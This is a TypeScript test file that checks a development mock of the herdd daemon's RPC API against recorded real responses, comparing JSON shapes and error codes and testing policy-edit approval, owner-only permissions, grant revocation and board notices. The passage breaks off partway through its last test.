// The drift test: the dev mock (mock.ts) must answer in herdd's shapes. For every recorded real
// answer in recorded/ it asks the mock the same thing and compares the two shapes: keys and
// value types, recursively. A field renamed or removed on either side fails. A field only one
// side has passes only where wire.md says it is optional (the table below quotes it). It needs
// no Rust and no running herd.
//
//   bun test crates/herdd/web/dev/
//
// When herdd's API changes, refresh the recordings with dev/record.ts (needs Rust), then make
// the mock match until this passes.

import { test, expect, describe } from "bun:test";
import { readdirSync, readFileSync } from "node:fs";
import { join, resolve } from "node:path";
import { createHash } from "node:crypto";
import { createMock, type Mock } from "./mock.ts";
import { herddHeaders, startDevServer, thumbAnswer } from "./server.ts";
import { serveContent, SAMPLE_STORE, resumeCommand, createThumbs } from "./library.ts";

const REC = join(import.meta.dir, "recorded");
const ROOT = resolve(import.meta.dir, "../../../..");
const WIRE = readFileSync(join(ROOT, "docs/reference/wire.md"), "utf8");

// ------------------------------------------------------------------ shapes

interface Shape { types: Set<string>; keys: Map<string, Shape> | null; el: Shape | null; opaque: boolean }

/** Objects whose keys depend on the kind or the data, compared as "an object" only. */
function opaque(path: string): boolean {
  return /\.(params|payload|subject|detail|unavailable)$/.test(path) || /\.(commands\[\]|command)\.result$/.test(path);
}

/** Fields wire.md marks optional, by the path of the object that holds them. */
const OPTIONAL: { parent: RegExp; method?: string; keys: string[]; wire: string }[] = [
  { parent: /\.sessions\[\]$/, keys: ["blocked_text", "status_at", "created_at", "last_milestone_at", "last_turn_at", "model", "composer_dirty", "restored", "has_news", "focusable", "unavailable", "guard", "delivery", "adopt_roles"], wire: "each left out when absent (or false)" },
  // The recordings are older than the judge's line; the mock's checkout-r1 has one.
  { parent: /\.sessions\[\]$/, keys: ["judged"], wire: "Left out while the judge never answered about it." },
  { parent: /^\$\.result$/, method: "policy.show", keys: ["pause_reason"], wire: "also `pause_reason` (additive)" },
  { parent: /^\$\.result$/, method: "policy.show", keys: ["kind", "class", "level", "trace"], wire: "with `kind`, also the `decide()` trace" },
  { parent: /^\$\.result$/, method: "items.get", keys: ["threads"], wire: "plus `\"threads\":[…]` when asked" },
  { parent: /^\$\.error$/, keys: ["next"], wire: "| `next` | optional: the command to run next |" },
  { parent: /^\$\.result$/, method: "board.get", keys: ["forge_why"], wire: "with `forge_why` saying why when it is not `ok`" },
  // The recordings come from the example profile, which has no supervisor; the mock's is on call.
  { parent: /^\$\.result$/, method: "board.get", keys: ["supervisor"], wire: "- `supervisor`: herd's supervisor, left out while it is `off` and none is set up" },
  { parent: /^\$\.result\.sections\.notices\[\]$/, method: "board.get", keys: ["supervisor"], wire: "A card of herd's supervisor also has `supervisor`" },
  // The recordings are older than lane grades; the mock's lane docs meets the bar.
  { parent: /^\$\.result\.sections\.notices\[\]$/, method: "board.get", keys: ["promote"], wire: "herd's card that a lane meets the `[grades]` bar also has `promote`" },
  // The recordings are older than backpressure; the mock's policy has the table.
  { parent: /^\$\.result$/, method: "board.get", keys: ["backpressure"], wire: "- `backpressure`: review backpressure, left out while the approved `policy.toml` has no `[backpressure]` table" },
  // The recordings are older than decision cards.
  { parent: /^\$\.result\.sections\.needs_you\[\]$/, method: "board.get", keys: ["card"], wire: "also has `card`, its decision card" },
  // The recordings are older than the cost ledger; the mock has one.
  { parent: /^\$\.result$/, method: "board.get", keys: ["costs"], wire: "- `costs`: the cost ledger rolled up, left out while it is empty and no budget or supervisor is set" },
  // The recordings come from the example profile, which has no lane; the mock's policy has one.
  { parent: /^\$\.result$/, method: "policy.show", keys: ["lanes"], wire: "also `lanes` (additive)" },
  { parent: /^\$\.result$/, method: "policy.show", keys: ["presets"], wire: "also `presets` (additive)" },
  { parent: /^\$\.result$/, method: "policy.show", keys: ["preset_lengths"], wire: "also `preset_lengths` (additive)" },
  { parent: /^\$\.result$/, method: "policy.show", keys: ["grades"], wire: "also `grades` (additive)" },
  // The recordings are older than [hand_back].
  { parent: /^\$\.result$/, method: "policy.show", keys: ["hand_back"], wire: "also `hand_back` (additive)" },
  { parent: /^\$\.result\.(items\[\]|item)$/, keys: ["lane"], wire: "an item also has `lane` (left out otherwise)" },
  // The recordings are older than `approved_by`; the mock's commands have none.
  { parent: /^\$\.result\.(commands\[\]|command)$/, keys: ["approved_by"], wire: "also has `approved_by` (left out otherwise)" },
  // The recordings are older than the stored trace on cmd.get.
  { parent: /^\$\.result\.command$/, method: "cmd.get", keys: ["trace"], wire: "`cmd.get` also gives `trace` when herd stored one with the command (left out otherwise)" },
];
const optional = (parent: string, key: string, method: string) =>
  OPTIONAL.some(o => o.parent.test(parent) && (!o.method || o.method === method) && o.keys.includes(key));

function shapeOf(v: unknown, path: string): Shape {
  const t = v === null ? "null" : Array.isArray(v) ? "array" : typeof v;
  const s: Shape = { types: new Set([t]), keys: null, el: null, opaque: opaque(path) };
  if (s.opaque) return s;
  if (t === "object") { s.keys = new Map(); for (const [k, x] of Object.entries(v as object)) s.keys.set(k, shapeOf(x, `${path}.${k}`)); }
  if (t === "array") for (const x of v as unknown[]) s.el = merge(s.el, shapeOf(x, `${path}[]`));
  return s;
}
function merge(a: Shape | null, b: Shape | null): Shape | null {
  if (!a) return b;
  if (!b) return a;
  const keys = a.keys && b.keys ? new Map(a.keys) : a.keys || b.keys ? new Map(a.keys || b.keys) : null;
  if (a.keys && b.keys) for (const [k, x] of b.keys) keys!.set(k, keys!.has(k) ? merge(keys!.get(k)!, x)! : x);
  return { types: new Set([...a.types, ...b.types]), keys, el: merge(a.el, b.el), opaque: a.opaque || b.opaque };
}
function compare(real: Shape, mock: Shape, path: string, method: string, out: string[]) {
  const rt = [...real.types].filter(t => t !== "null"), mt = [...mock.types].filter(t => t !== "null");
  if (rt.length && mt.length && !rt.some(t => mt.includes(t))) out.push(`${path}: herdd sends ${rt.join("|")}, the mock ${mt.join("|")}`);
  if (real.opaque || mock.opaque) return;
  if (real.keys && mock.keys) {
    for (const k of real.keys.keys()) if (!mock.keys.has(k) && !optional(path, k, method)) out.push(`${path}.${k}: herdd sends it, the mock does not`);
    for (const k of mock.keys.keys()) if (!real.keys.has(k) && !optional(path, k, method)) out.push(`${path}.${k}: the mock sends it, herdd does not`);
    for (const [k, r] of real.keys) if (mock.keys.has(k)) compare(r, mock.keys.get(k)!, `${path}.${k}`, method, out);
  }
  if (real.el && mock.el) compare(real.el, mock.el, `${path}[]`, method, out);
}
/** The differences between a real answer and the mock's, as sentences. */
export function drift(real: unknown, mock: unknown, method = ""): string[] {
  const out: string[] = [];
  compare(shapeOf(real, "$"), shapeOf(mock, "$"), "$", method, out);
  return out;
}

// ------------------------------------------------------------------ the mock's side of each recording

const ACK = "c_01JFA1B2C3D4E5F6G7H8J9K003";
const CLICK = "c_01JFA1B2C3D4E5F6G7H8J9K002"; // session.close at click
const SUGGEST = "c_01JFA1B2C3D4E5F6G7H8J9K004"; // nudge.continue at suggest
const DONE = "c_01JFA1B2C3D4E5F6G7H8J9K006";
const WORKING = "s_01JFA0Q8Z6T0V9W4K3M7N5P1B2";
const RESTING = "s_01JFA0Q8Z6T0V9W4K3M7N5P1D4";
const BLOCKED = "s_01JFA0Q8Z6T0V9W4K3M7N5P1G7";
let idn = 0;
const cid = () => "c_01M8J0000000000000000" + String(++idn).padStart(5, "0");
const sha = (t: string) => "sha256:" + createHash("sha256").update(t).digest("hex");
type R = (method: string, params?: any) => any;
/** The sample ack's policy.toml as ack.file hands it out, and an edit of it. */
const livePolicy = (r: R) => r("ack.file", { id: ACK, file: "policy.toml" }).result;
const editPolicy = (base: string, content: string) => ({ id: ACK, edits: [{ file: "policy.toml", base_hash: base, content }], confirm: true });
/** policy.toml with the nudge.report line broken (an unterminated string), and its line. */
function brokenPolicy(text: string): { text: string; line: number } {
  const lines = text.split("\n");
  const at = lines.findIndex(l => l.startsWith('"nudge.report"'));
  lines[at] = lines[at].replace('"suggest"', '"suggest');
  return { text: lines.join("\n"), line: at + 1 };
}
const ownerPolicy = (text: string) => text.replace(/^("nudge\.report"\s*=\s*)"suggest"/m, '$1"click"');

type Call = (m: Mock, r: (method: string, params?: any) => any) => any;
/** The dev content host's answer to one path: status and the headers record.ts keeps. */
function content(path: string) {
  const port = 4850;
  const req = new Request(`http://127.0.0.1:${port}${path}`, { headers: { Host: `localhost:${port}` } });
  const r = serveContent(req, new URL(req.url), SAMPLE_STORE, port);
  const keep = ["content-security-policy", "x-content-type-options", "referrer-policy", "permissions-policy", "cache-control", "cross-origin-resource-policy", "location", "set-cookie", "access-control-allow-origin"];
  const headers: Record<string, string> = {};
  for (const k of keep) { const v = r.headers.get(k); if (v != null) headers[k] = v.split(String(port)).join("<port>"); }
  return { status: r.status, headers };
}
/** The dev server's answer to a page preview once the cookie is checked: status and the headers
 *  record.ts keeps. */
function thumb(m: Mock, path: string) {
  const port = 4850;
  const r = thumbAnswer(herddHeaders(`http://localhost:${port}`), m.thumbs, path);
  const keep = ["content-type", "content-security-policy", "x-content-type-options", "referrer-policy", "cache-control", "cross-origin-resource-policy", "set-cookie", "access-control-allow-origin"];
  const headers: Record<string, string> = {};
  for (const k of keep) { const v = r.headers.get(k); if (v != null) headers[k] = v.split(String(port)).join("<port>"); }
  return { status: r.status, headers };
}
/** Opens an away window as the owner on the web. */
function awayOpen(r: (method: string, params?: Record<string, unknown>) => any) {
  r("cmd.submit", { id: cid(), kind: "grant.create", params: { origin: "away", kinds: ["nudge.ci", "close.done"], level: "auto", expires_at: new Date(Date.now() + 7200000).toISOString() } });
}
const SPECS: Record<string, { scenario?: string; opts?: Record<string, unknown>; call: Call }> = {
  "prs.list": { call: (_, r) => r("prs.list") },
  "library.list.unavailable": { opts: { libraryRoot: null }, call: (_, r) => r("library.list") },
  "settings.get": { call: (_, r) => r("settings.get") },
  "settings.set": { call: (_, r) => r("settings.set", { hidden: ["acme/example"] }) },
  "library.list.all": { call: (_, r) => r("library.list") },
  "library.list.session": { call: (_, r) => r("library.list", { session: RESTING }) },
  "library.list.filtered": { call: (_, r) => r("library.list", { q: "widget", category: "reviews" }) },
  "library.get.page": { call: (_, r) => r("library.get", { path: "reviews/widget-review" }) },
  "library.get.worker": { call: (_, r) => r("library.get", { path: "plans/checkout-plan" }) },
  "library.get.not_found": { call: (_, r) => r("library.get", { path: "reviews/nothing-here" }) },
  "library.comment.not_sent": { call: (_, r) => r("library.comment", { path: "designs/onboarding-flow", text: "Three screens is one too many" }) },
  "library.get.thread": { call: (_, r) => { r("library.comment", { path: "designs/onboarding-flow", text: "Three screens is one too many" }); return r("library.get", { path: "designs/onboarding-flow" }); } },
  "content.page": { call: () => content("/a/reviews/widget-review/") },
  "content.folder": { call: () => content("/a/reviews/widget-review") },
  "content.missing": { call: () => content("/a/reviews/nothing-here/") },
  "content.root": { call: () => content("/") },
  "content.api": { call: () => content("/api/rpc") },
  "thumb.get": { call: m => thumb(m, "reviews/widget-review") },
  "thumb.missing": { call: m => thumb(m, "notes/scratch") },
  "api.session": { call: m => m.session("t") },
  hello: { call: (_, r) => r("hello", { client: "herd-web" }) },
  "board.get.fresh": { scenario: "empty", call: (_, r) => r("board.get") },
  "board.get.suggestion": { call: (_, r) => r("board.get") },
  "board.get.live": { call: (_, r) => r("board.get") },
  "board.get.blocked": { call: (_, r) => r("board.get") },
  "sessions.list.blocked": { call: (_, r) => r("sessions.list") },
  "board.get.paused": { scenario: "paused", call: (_, r) => r("board.get") },
  // An away window: the owner opens one, ends it; a kind outside [away] is refused.
  "cmd.submit.grant_bad": { call: (_, r) => r("cmd.submit", { id: cid(), kind: "grant.create", params: { origin: "away", kinds: ["session.close"], expires_at: new Date(Date.now() + 7200000).toISOString() } }) },
  "cmd.submit.grant_create": { call: (_, r) => r("cmd.submit", { id: cid(), kind: "grant.create", params: { origin: "away", kinds: ["nudge.ci", "close.done"], level: "auto", expires_at: new Date(Date.now() + 7200000).toISOString() } }) },
  "board.get.away": { call: (_, r) => { awayOpen(r); return r("board.get"); } },
  "policy.show.away": { call: (_, r) => { awayOpen(r); return r("policy.show"); } },
  "cmd.submit.grant_revoke": { call: (_, r) => { awayOpen(r); return r("cmd.submit", { id: cid(), kind: "grant.revoke", params: { origin: "away" } }); } },
  "cmd.submit.grant_revoke_not_found": { call: (_, r) => r("cmd.submit", { id: cid(), kind: "grant.revoke", params: { grant: "c_01JFA1B2C3D4E5F6G7H8J9KZZZ" } }) },
  // A shell pauses and asks to resume; the owner approves it with the second confirmation.
  // That loosening is not the owner's own, so its notice is under `notices`.
  "board.get.notice": {
    call: (m, r) => {
      const shell = { kind: "local", channel: "socket" };
      m.rpc({ id: "p", method: "cmd.submit", params: { id: cid(), kind: "policy.pause", params: {} } }, shell);
      const c = m.rpc({ id: "q", method: "cmd.submit", params: { id: cid(), kind: "policy.resume", params: {} } }, shell).result.command;
      r("cmd.approve", { id: c.id, confirm: true });
      return r("board.get");
    },
  },
  "sessions.list.fresh": { scenario: "empty", call: (_, r) => r("sessions.list") },
  "sessions.list.live": { call: (_, r) => r("sessions.list") },
  "sessions.list.news": { call: (_, r) => r("sessions.list") },
  "layout.get.off": { scenario: "empty", call: (_, r) => r("layout.get") },
  "layout.get.live": { call: (_, r) => r("layout.get") },
  "pane.peek": { call: (_, r) => r("pane.peek", { panes: r("sessions.list").result.sessions.map((s: any) => s.pane).slice(0, 24), lines: 12 }) },
  "cmd.list.pending": { call: (_, r) => r("cmd.list", { statuses: ["suggested", "approved", "running"], limit: 200 }) },
  "cmd.list.all": { call: (_, r) => r("cmd.list", { limit: 200 }) },
  "cmd.list.session": { call: (_, r) => r("cmd.list", { session: RESTING, limit: 50 }) },
  "cmd.get.suggested": { call: (_, r) => r("cmd.get", { id: CLICK }) },
  "cmd.get.done": { call: (_, r) => r("cmd.get", { id: DONE }) },
  "cmd.get.not_found": { call: (_, r) => r("cmd.get", { id: "c_01JFA1B2C3D4E5F6G7H8J9KZZZ" }) },
  "ack.diff": { scenario: "empty", call: (_, r) => r("ack.diff", { id: r("cmd.list", { statuses: ["suggested"] }).result.commands[0].id }) },
  "cmd.approve.ack": { call: (_, r) => r("cmd.approve", { id: ACK }) },
  "ack.file": { call: (_, r) => r("ack.file", { id: ACK, file: "policy.toml" }) },
  "ack.approve_edited.changed": { call: (_, r) => r("ack.approve_edited", editPolicy(sha("an older copy"), livePolicy(r).content)) },
  "ack.approve_edited.invalid": { call: (_, r) => { const f = livePolicy(r); return r("ack.approve_edited", editPolicy(f.live_hash, brokenPolicy(f.content).text)); } },
  "ack.approve_edited.done": { call: (_, r) => { const f = livePolicy(r); return r("ack.approve_edited", editPolicy(f.live_hash, ownerPolicy(f.content))); } },
  "cmd.approve.start": { call: (_, r) => r("cmd.approve", { id: CLICK }) },
  "items.list": { call: (_, r) => r("items.list") },
  "items.get": { call: (_, r) => r("items.get", { item: "checkout/2a" }) },
  "events.read.fresh": { scenario: "empty", call: (_, r) => r("events.read", { since: "0", limit: 250 }) },
  "events.read.recent": { call: (m, r) => r("events.read", { since: `${m.epoch}:${Number(m.head().split(":")[1]) - 10}`, limit: 250 }) },
  "events.read.session": { call: (_, r) => r("events.read", { since: "0", session: BLOCKED, limit: 250 }) },
  "events.read.gap": { call: (_, r) => r("events.read", { since: "ffffffff:5", limit: 10 }) },
  "events.read.after_writes": {
    call: (m, r) => {
      const from = m.head();
      r("cmd.submit", { id: cid(), kind: "message.post", params: { to: RESTING, text: "The spec moved." } });
      r("cmd.submit", { id: cid(), kind: "policy.pause", params: { reason: "lunch" } });
      r("cmd.submit", { id: cid(), kind: "policy.resume", params: {} });
      r("cmd.dismiss", { id: SUGGEST });
      return r("events.read", { since: from, limit: 250 });
    },
  },
  "events.ack": { call: (m, r) => r("events.ack", { consumer: "inbox", cursor: m.head() }) },
  "policy.show.pending": { call: (_, r) => r("policy.show") },
  "policy.show.kind": { call: (_, r) => r("policy.show", { kind: "session.close" }) },
  "policy.show.paused": { scenario: "paused", call: (_, r) => r("policy.show") },
  "unknown_method": { call: (_, r) => r("board.nothing") },
  "cmd.submit.message": { call: (_, r) => r("cmd.submit", { id: cid(), kind: "message.post", params: { to: RESTING, text: "The spec moved to docs/spec.md." } }) },
  "cmd.submit.reply": { call: (_, r) => r("cmd.submit", { id: cid(), kind: "pane.reply", params: { session: RESTING, text: "Use the second option, please." } }) },
  "cmd.submit.focus": { call: (_, r) => r("cmd.submit", { id: cid(), kind: "pane.focus", params: { session: WORKING } }) },
  "cmd.submit.focus_pane": {
    // A pane herd did not start, by its herdr pane id.
    call: (_, r) => {
      const panes = r("layout.get").result.workspaces.flatMap((w: any) => w.tabs.flatMap((t: any) => t.panes));
      return r("cmd.submit", { id: cid(), kind: "pane.focus", params: { pane: panes.find((p: any) => !p.session).pane } });
    },
  },
  "cmd.submit.unsupported": { call: (_, r) => r("cmd.submit", { id: cid(), kind: "merge", params: { item: "checkout/1c", sha: "9f2c1ab" } }) },
  "cmd.submit.not_found": { call: (_, r) => r("cmd.submit", { id: cid(), kind: "pane.focus", params: { session: "w9:p9" } }) },
  "cmd.submit.bad_kind": { call: (_, r) => r("cmd.submit", { id: cid(), kind: "nothing.here", params: {} }) },
  "cmd.submit.pause": { call: (_, r) => r("cmd.submit", { id: cid(), kind: "policy.pause", params: { reason: "lunch break" } }) },
  "cmd.submit.paused_act": { scenario: "paused", call: (_, r) => r("cmd.submit", { id: cid(), kind: "session.close", params: { session: RESTING, force: false } }) },
  "cmd.approve.paused": {
    scenario: "paused",
    call: (_, r) => r("cmd.approve", { id: r("cmd.submit", { id: cid(), kind: "session.close", params: { session: RESTING, force: false } }).result.command.id }),
  },
  "cmd.submit.resume": { scenario: "paused", call: (_, r) => r("cmd.submit", { id: cid(), kind: "policy.resume", params: {} }) },
  "cmd.dismiss": { call: (_, r) => r("cmd.dismiss", { id: SUGGEST }) },
  "cmd.dismiss.not_suggested": { call: (_, r) => r("cmd.dismiss", { id: DONE }) },
  "sse.events": {
    call: m => {
      const a = m.after(`${m.epoch}:${Number(m.head().split(":")[1]) - 6}`);
      if (!("events" in a)) throw new Error("the mock answered a gap");
      return a.events.map(e => ({ id: e.cursor, event: e.kind, data: e }));
    },
  },
  "sse.gap": { call: m => { const a = m.after("ffffffff:5"); return "gap" in a ? [{ event: "gap", data: a.gap }] : []; } },
  "sessions.timeline": { call: (_, r) => r("sessions.timeline") },
};

const recordings = readdirSync(REC).filter(f => f.endsWith(".json")).sort().map(f => JSON.parse(readFileSync(join(REC, f), "utf8")));

// Recordings of one method are one picture of its shape: a field one call did not show (a
// blocked row in a board without one) is still herdd's. The same goes for the mock's answers.
const group = (r: { label: string; method: string }) => (r.label.startsWith("sse.") ? r.label : r.method);
const realShape = new Map<string, Shape>();
for (const r of recordings) realShape.set(group(r), merge(realShape.get(group(r)) || null, shapeOf(r.response, "$"))!);
const mockShapes = new Map<string, Shape>();
function mockShape(g: string): Shape {
  if (!mockShapes.has(g)) {
    let s: Shape | null = null;
    for (const r of recordings) if (group(r) === g) s = merge(s, shapeOf(ask(r.label), "$"));
    mockShapes.set(g, s!);
  }
  return mockShapes.get(g)!;
}

function ask(label: string): any {
  const spec = SPECS[label];
  const m = createMock({ scenario: spec.scenario || "default", tickMs: 0, actMs: 0, ...(spec.opts || {}) });
  try {
    let n = 0;
    return spec.call(m, (method, params = {}) => m.rpc({ id: "m" + ++n, method, params }));
  } finally { m.stop(); }
}

// ------------------------------------------------------------------ tests

test("there are recordings, and every one has a mock call (and every mock call a recording)", () => {
  expect(recordings.length).toBeGreaterThan(30);
  const labels = recordings.map(r => r.label);
  expect(labels.filter(l => !SPECS[l])).toEqual([]);
  expect(Object.keys(SPECS).filter(l => !labels.includes(l))).toEqual([]);
});

describe("the mock answers in herdd's shapes", () => {
  for (const rec of recordings) {
    test(rec.label, () => {
      const mine = ask(rec.label);
      const out: string[] = [];
      compare(realShape.get(group(rec))!, mockShape(group(rec)), "$", rec.method, out);
      expect(out).toEqual([]);
      // An error is the same error: clients branch on the code only.
      if (rec.response && rec.response.error) expect(mine.error?.code).toBe(rec.response.error.code);
      else if (rec.response && "result" in rec.response) expect(mine.error).toBeUndefined();
      // Where herdd gives a reason, the board branches on it too.
      if (rec.response?.error?.detail?.reason) expect(mine.error.detail?.reason).toBe(rec.response.error.detail.reason);
      // A refused edit: the same message form and detail (file, line, errors) as herdd's.
      if (rec.label === "ack.approve_edited.invalid") {
        expect(drift(rec.response.error.detail, mine.error.detail)).toEqual([]);
        expect(drift(rec.response.error.detail.errors, mine.error.detail.errors)).toEqual([]);
        for (const e of [rec.response.error, mine.error]) {
          expect(typeof e.detail.line).toBe("number");
          expect(e.message.startsWith(`${e.detail.file} line ${e.detail.line}: `)).toBe(true);
        }
      }
      // Approved with changes: the result's record of what was installed and edited.
      if (rec.label === "ack.approve_edited.done") {
        expect(mine.result.command.status).toBe(rec.response.result.command.status);
        expect(drift(rec.response.result.command.result, mine.result.command.result)).toEqual([]);
      }
      // Approving while paused: the same status and reason as herdd (wire.md: a paused act is
      // stored suggested with reason paused, and approve hands it back unchanged).
      if (rec.label === "cmd.approve.paused") {
        expect(mine.result.command.status).toBe(rec.response.result.command.status);
        expect(mine.result.command.reason).toBe(rec.response.result.command.reason);
      }
      // The content host and the page previews: the dev server sends exactly herdd's status and
      // headers.
      if (rec.label.startsWith("content.") || rec.label.startsWith("thumb.")) expect(mine).toEqual(rec.response);
      // SSE frames: the id is the event's cursor and the event name its kind, on both sides.
      if (rec.label.startsWith("sse.")) {
        expect(mine.length).toBeGreaterThan(0);
        for (const f of [...rec.response, ...mine]) {
          if (f.event === "gap") { expect(f.id).toBeUndefined(); expect(f.data.code).toBe("gap"); continue; }
          expect(f.id).toBe(f.data.cursor);
          expect(f.event).toBe(f.data.kind);
        }
      }
    });
  }
});

describe("approving with the owner's changes in the mock", () => {
  const fresh = () => {
    const m = createMock({ tickMs: 0, actMs: 0 });
    let n = 0;
    const r: R = (method, params = {}) => m.rpc({ id: "t" + ++n, method, params });
    return { m, r };
  };

  test("the edit is installed: ack done, live text the owner's, levels from the edited policy.toml, herdd's events", () => {
    const { m, r } = fresh();
    try {
      const f = livePolicy(r);
      expect(f.matches).toBe(true);
      expect(f.live_hash).toBe(sha(f.content));
      expect(r("policy.show").result.levels["nudge.report"]).toBe("suggest");
      const from = m.head();
      const owner = ownerPolicy(f.content);
      const v = r("ack.approve_edited", editPolicy(f.live_hash, owner)).result.command;
      expect(v.status).toBe("done");
      expect(v.result.installed.map((x: any) => x.file)).toEqual(["templates/nudges/ci.txt", "rules.toml"]);
      expect(v.result.edited).toEqual([{ file: "policy.toml", agent_hash: f.live_hash, owner_hash: sha(owner), agent_copy: "state/agent-versions/" + f.live_hash.slice(7), agent_size: f.content.length }]);
      const p = r("policy.show").result;
      expect(p.pending).toEqual([]);
      // The edited file sets the levels: the owner's nudge.report, the agent's nudge.ci.
      expect(p.levels["nudge.report"]).toBe("click");
      expect(p.levels["nudge.ci"]).toBe("auto");
      const after = r("ack.file", { id: ACK, file: "policy.toml" }).result;
      expect(after.content).toBe(owner);
      expect(after.matches).toBe(false);
      const evs = r("events.read", { since: from, limit: 50 }).result.events;
      // The owner's own approve records its loosenings and raises no notice.
      expect(evs.map((e: any) => e.kind)).toEqual(["cmd.approved", "cmd.finished", "policy.loosened", "policy.loosened", "policy.loosened", "config.loaded"]);
      expect(evs[4].payload.detail).toEqual({ agent_hash: f.live_hash, content_hash: sha(owner), edited: true, file: "policy.toml" });
      expect(r("cmd.get", { id: ACK }).result.command.status).toBe("done");
    } finally { m.stop(); }
  });

  test("every refusal leaves the ack open and the file as it was", () => {
    const { m, r } = fresh();
    try {
      const f = livePolicy(r);
      const good = editPolicy(f.live_hash, ownerPolicy(f.content));
      const cases: [any, string, string | undefined][] = [
        [{ ...good, confirm: undefined }, "precondition", "confirm"],
        [{ ...good, edits: [] }, "bad_request", undefined],
        [{ ...good, edits: [good.edits[0], good.edits[0]] }, "bad_request", undefined],
        [{ ...good, edits: [{ file: "profile.toml", base_hash: f.live_hash, content: "schema = 0\n" }] }, "bad_request", "not_listed"],
        [editPolicy(sha("an older copy"), f.content), "precondition", "changed"],
        [editPolicy(f.live_hash, brokenPolicy(f.content).text), "bad_request", "invalid"],
      ];
      for (const [params, code, reason] of cases) {
        const e = r("ack.approve_edited", params).error;
        expect(e?.code).toBe(code);
        if (reason) expect(e.detail.reason).toBe(reason);
      }
      const bad = r("ack.approve_edited", editPolicy(f.live_hash, brokenPolicy(f.content).text)).error;
      expect(bad.detail.line).toBe(brokenPolicy(f.content).line);
      expect(bad.detail.file).toBe("policy.toml");
      expect(r("ack.file", { id: ACK, file: "profile.toml" }).error.detail.reason).toBe("not_listed");
      expect(r("cmd.get", { id: ACK }).result.command.status).toBe("suggested");
      expect(livePolicy(r).content).toBe(f.content);
    } finally { m.stop(); }
  });

  test("only the owner on the web: an agent is owner_required, ack.file off the web is bad_request", () => {
    const { m, r } = fresh();
    try {
      const f = livePolicy(r);
      const agent = { kind: "session", channel: "socket" };
      expect(m.rpc({ id: "a", method: "ack.approve_edited", params: editPolicy(f.live_hash, ownerPolicy(f.content)) }, agent).error.code).toBe("owner_required");
      expect(m.rpc({ id: "b", method: "ack.file", params: { id: ACK, file: "policy.toml" } }, agent).error.code).toBe("bad_request");
      expect(r("cmd.get", { id: ACK }).result.command.status).toBe("suggested");
    } finally { m.stop(); }
  });
});

test("revoking a grant that ended already is done with revoked: [] in the mock, as herdd answers", () => {
  const m = createMock({ scenario: "default", tickMs: 0, actMs: 0 });
  let n = 0;
  const r = (method: string, params: Record<string, unknown> = {}) => m.rpc({ id: "g" + ++n, method, params });
  try {
    const g = r("cmd.submit", { id: cid(), kind: "grant.create", params: { origin: "away", kinds: ["nudge.ci"], level: "auto", expires_at: new Date(Date.now() + 7200000).toISOString() } }).result.command;
    const first = r("cmd.submit", { id: cid(), kind: "grant.revoke", params: { grant: g.id } }).result.command;
    expect(first.result.revoked).toEqual([g.id]);
    const again = r("cmd.submit", { id: cid(), kind: "grant.revoke", params: { grant: g.id } });
    expect(again.error).toBeUndefined();
    expect(again.result.command.status).toBe("done");
    expect(again.result.command.result.revoked).toEqual([]);
  } finally { m.stop(); }
});

describe("notices in the mock", () => {
  const fresh = (scenario = "default") => {
    const m = createMock({ scenario, tickMs: 0, actMs: 0 });
    let n = 0;
    const r: R = (method, params = {}) => m.rpc({ id: "n" + ++n, method, params });
    return { m, r };
  };
  const loosenedNotices = (r: R, from: string) => r("events.read", { since: from, limit: 200 }).result.events.filter((e: any) => e.kind === "notice.raised" && e.payload.kind === "loosened");

  test("the owner's own approve and resume raise no notice; Needs you is empty after the first approve", () => {
    const { m, r } = fresh("empty");
    try {
      const from = m.head();
      const ack = r("cmd.list", { statuses: ["suggested"] }).result.commands[0];
      expect(r("cmd.approve", { id: ack.id }).result.command.status).toBe("done");
      r("cmd.submit", { id: cid(), kind: "policy.pause", params: {} });
      r("cmd.submit", { id: cid(), kind: "policy.resume", params: {} });
      expect(loosenedNotices(r, from)).toEqual([]);
      const b = r("board.get").result;
      expect(b.sections.needs_you).toEqual([]);
      expect(b.sections.notices).toEqual([]);
      expect(b.unseen).toBe(0);
    } finally { m.stop(); }
  });

  test("a shell's resume, approved with the second confirmation, shows under notices, never needs_you", () => {
    const { m, r } = fresh();
    try {
      const shell = { kind: "local", channel: "socket" };
      const before = r("board.get").result;
      expect(before.sections.needs_you.some((x: any) => x.why === "notice")).toBe(false);
      expect(before.sections.notices.length).toBe(before.unseen);
      m.rpc({ id: "p", method: "cmd.submit", params: { id: cid(), kind: "policy.pause", params: {} } }, shell);
      const c = m.rpc({ id: "q", method: "cmd.submit", params: { id: cid(), kind: "policy.resume", params: {} } }, shell).result.command;
      expect(c.status).toBe("suggested");
      expect(r("cmd.approve", { id: c.id }).error.detail.reason).toBe("confirm");
      expect(r("cmd.approve", { id: c.id, confirm: true }).result.command.status).toBe("done");
      const b = r("board.get").result;
      expect(b.paused).toBe(false);
      expect(b.sections.needs_you.some((x: any) => x.why === "notice")).toBe(false);
      expect(b.sections.notices[0].text).toBe("herd resumed");
      expect(typeof b.sections.notices[0].since).toBe("string");
      expect(b.unseen).toBe(before.unseen + 1);
      r("events.ack", { consumer: "inbox", cursor: b.cursor });
      const after = r("board.get").result;
      expect(after.sections.notices).toEqual([]);
      expect(after.unseen).toBe(0);
    } finally { m.stop(); }
  });

  test("a restored session and an unmapped mode are rows of needs_you; an unknown notice is not shown twice", () => {
    const { m, r } = fresh();
    try {
      const b = r("board.get").result;
      // The sample's restored notice (desk) is an `unconfirmed` row with its text, not a notice.
      const restored = b.sections.needs_you.find((x: any) => x.why === "unconfirmed");
      expect(restored.key.startsWith("event:")).toBe(true);
      expect(restored.text).toContain("restored by herdr");
      expect(b.sections.notices.some((x: any) => /restored/.test(x.text || ""))).toBe(false);
      expect(b.sections.notices.length).toBe(b.unseen);
      // A herdd-filed resume the owner approves raises its notice: only herdd's ack is the owner's own.
      const c = r("cmd.submit", { id: cid(), kind: "policy.pause", params: {} });
      expect(c.result.command.status).toBe("done");
      const herdd = { kind: "herdd", channel: "internal" };
      const q = m.rpc({ id: "h", method: "cmd.submit", params: { id: cid(), kind: "policy.resume", params: {} } }, herdd as any);
      expect(q.result.command.status).toBe("suggested");
      expect(r("cmd.approve", { id: q.result.command.id, confirm: true }).result.command.status).toBe("done");
      expect(r("board.get").result.sections.notices[0].text).toBe("herd resumed");
    } finally { m.stop(); }
  });
});

test("the drift check fails on a renamed or removed field, on either side", () => {
  const real = { id: "r1", result: { sessions: [{ id: "s1", name: "a", status: "idle", has_news: true }] } };
  expect(drift(real, real, "sessions.list")).toEqual([]);
  const renamed = { id: "m1", result: { sessions: [{ id: "s1", title: "a", status: "idle" }] } };
  expect(drift(real, renamed, "sessions.list")).toEqual([
